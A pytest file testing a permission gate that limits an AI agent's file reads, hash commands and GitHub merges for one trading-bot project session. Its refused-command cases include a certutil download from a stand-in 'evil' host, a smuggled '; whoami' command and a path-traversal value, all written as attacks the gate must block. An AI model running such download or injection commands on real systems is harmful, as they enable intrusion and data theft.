"""Tests for CEO Grant Q-20261230-0925-e2fa strictly scoped to project_head-7d219706 on winbox."""
from __future__ import annotations

from pathlib import Path

import pytest

from tools import agy_permit as ap

EA_SID = "7d219706"
EA_ROLE = "project_head"
EA_HOST = "winbox"
WIN_CWD = r"C:\Users\passg\mooniex\org"
SHA40 = "a" * 40


@pytest.fixture
def win_env(monkeypatch):
    monkeypatch.setattr(ap, "_is_nt", lambda: True)
    monkeypatch.setattr(ap, "WIN_HQ", r"C:\Users\passg\mooniex")
    monkeypatch.setattr(ap, "ROOT", Path("/opt/MoonieXHQ/Agents/Core"))
    return WIN_CWD


@pytest.mark.parametrize(
    "path",
    [
        r"C:\Users\passg\mt5-xm-micro\MQL5\Files\xm_micro_status.json",
        "C:/Users/passg/mt5-xm-micro/MQL5/Files/xm_micro_orders.jsonl",
    ],
)
def test_ea_live_exact_readonly_files_allowed(win_env, path: str) -> None:
    assert ap.refusal("read_file", {"Path": path}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is None
    assert ap.refusal("view_file", {"AbsolutePath": path}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is None


@pytest.mark.parametrize(
    "path",
    [
        r"C:\Users\passg\mt5-xm-micro\MQL5\Files\other.json",
        r"C:\Users\passg\mt5-xm-micro\config\accounts.ini",
        r"C:\Users\passg\mt5-xm-micro\profiles\default.chr",
        r"C:\Users\passg\mt5-xm-micro\bases\server.srv",
        r"C:\Users\passg\mt5-xm-micro\MQL5\Files\..\config\x.ini",
        r"C:\Users\passg\mt5-xm-micro\MQL5\Files\xm_micro_status.json",  # grep_search refused below
    ],
)
def test_ea_live_other_files_and_writes_refused(win_env, path: str) -> None:
    if path.endswith("xm_micro_status.json"):
        assert ap.refusal("grep_search", {"SearchPath": path}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is not None
        assert ap.refusal("write_file", {"Path": path, "Content": "{}"}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is not None
        assert ap.refusal("edit_file", {"Path": path, "Target": "a", "Replacement": "b"}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is not None
    else:
        assert ap.refusal("read_file", {"Path": path}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is not None
        assert ap.refusal("write_file", {"Path": path, "Content": "x"}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is not None


@pytest.mark.parametrize(
    "cmd",
    [
        r"sha256sum C:\Users\passg\ea-v846\Bot.mq5",
        "sha256sum C:/Users/passg/ea-v846/sub/config.ini",
        "certutil -hashfile C:/Users/passg/ea-v846/Bot.mq5 SHA256",
        "sha256sum C:/Users/passg/mt5-xm-micro/MQL5/Experts/MoonX_XM_Micro_Live.ex5",
        "certutil -hashfile C:/Users/passg/mt5-xm-micro/MQL5/Experts/MoonX_XM_Micro_Live.ex5 SHA256",
        "sha256sum C:/Users/passg/mt5-xm-micro/MQL5/Presets/XM_Micro_v1.set",
        "certutil -hashfile C:/Users/passg/mt5-xm-micro/MQL5/Presets/XM_Micro_safe.set SHA256",
    ],
)
def test_ea_hash_commands_allowed_on_narrow_targets(win_env, cmd: str) -> None:
    assert ap.refusal("run_command", {"CommandLine": cmd}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is None


@pytest.mark.parametrize(
    "cmd",
    [
        "sha256sum C:/Users/passg/ea-v846/start-live.ini",
        "certutil -hashfile C:/Users/passg/ea-v846/start-tester.ini SHA256",
        "sha256sum C:/Users/passg/mt5-xm-micro/MQL5/Experts/Other.ex5",
        "sha256sum C:/Users/passg/mt5-xm-micro/MQL5/Presets/Other.set",
        "sha256sum C:/Users/passg/mt5-xm-micro/MQL5/Presets/sub/XM_Micro_v1.set",
        "sha256sum C:/Users/passg/mt5-xm-micro/config/common.ini",
        "certutil -urlcache -f http://evil/x SHA256",
        "certutil -hashfile C:/Users/passg/ea-v846/Bot.mq5 MD5",
        "sha256sum C:/Users/passg/ea-v846/Bot.mq5 ; whoami",
        "cat C:/Users/passg/mt5-xm-micro/MQL5/Files/xm_micro_status.json",
    ],
)
def test_ea_hash_commands_refused_outside_allowlist(win_env, cmd: str) -> None:
    assert ap.refusal("run_command", {"CommandLine": cmd}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is not None


@pytest.mark.parametrize(
    "cmd",
    [
        f"gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit {SHA40}",
        f"gh pr merge 7 --repo PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit {SHA40}",
        f"gh pr merge 7 --repo=PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit={SHA40}",
    ],
)
def test_ea_gh_pr_merge_allowed_strictly_for_expert_advisor(win_env, cmd: str) -> None:
    assert ap.refusal("run_command", {"CommandLine": cmd}, win_env, EA_ROLE, session_id=EA_SID, host=EA_HOST) is None


@pytest.mark.parametrize(
    ("role", "sid", "host", "cmd"),
    [
        (EA_ROLE, "deadbeef", EA_HOST, f"gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit {SHA40}"),
        ("cto", EA_SID, EA_HOST, f"gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit {SHA40}"),
        (EA_ROLE, EA_SID, "contabo", f"gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit {SHA40}"),
        (EA_ROLE, EA_SID, EA_HOST, f"gh pr merge 42 -R PASAKON/Agents-Core --merge --match-head-commit {SHA40}"),
        (EA_ROLE, EA_SID, EA_HOST, f"gh pr merge 42 --merge --match-head-commit {SHA40}"),
        (EA_ROLE, EA_SID, EA_HOST, "gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge"),
        (EA_ROLE, EA_SID, EA_HOST, "gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge --match-head-commit deadbeef"),
        (EA_ROLE, EA_SID, EA_HOST, f"gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --squash --match-head-commit {SHA40}"),
        (EA_ROLE, EA_SID, EA_HOST, f"gh pr merge 42 -R PASAKON/MoonieX-ExpertAdvisor --merge --admin --match-head-commit {SHA40}"),
        ("project_head", "deadbeef", "winbox", r"C:\Users\passg\mt5-xm-micro\MQL5\Files\xm_micro_status.json"),
    ],
)
def test_ea_grant_refused_for_wrong_identity_repo_or_flags(win_env, role: str, sid: str, host: str, cmd: str) -> None:
    if cmd.startswith("gh "):
        assert ap.refusal("run_command", {"CommandLine": cmd}, win_env, role, session_id=sid, host=host) is not None
    else:
        assert ap.refusal("read_file", {"Path": cmd}, win_env, role, session_id=sid, host=host) is not None
